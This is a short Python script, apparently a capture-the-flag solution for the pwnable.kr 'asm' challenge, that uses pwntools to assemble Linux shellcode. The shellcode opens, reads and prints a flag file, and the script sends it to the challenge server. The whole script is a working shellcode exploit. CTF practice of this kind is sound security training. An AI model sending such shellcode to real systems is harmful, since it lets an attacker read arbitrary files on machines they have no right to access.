from pwn import *

context.arch = "amd64"
context.os = "linux"
filename = b"this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong\x00"

sc = asm(
    shellcraft.open(filename, 0, 0) # open will return the fd in rax -->we pass that in read
    + shellcraft.read("rax", "rsp", 256) # read will return the byte count in rax -->we pass that in write
    + shellcraft.write(1, "rsp", "rax") # 1 is for stdout
    + shellcraft.exit(0)
)

print(sc)

r = remote("pwnable.kr",10015)
banner = r.recvuntil(b"shellcode:")
print(banner)
r.sendline(sc)
print(r.recvall())
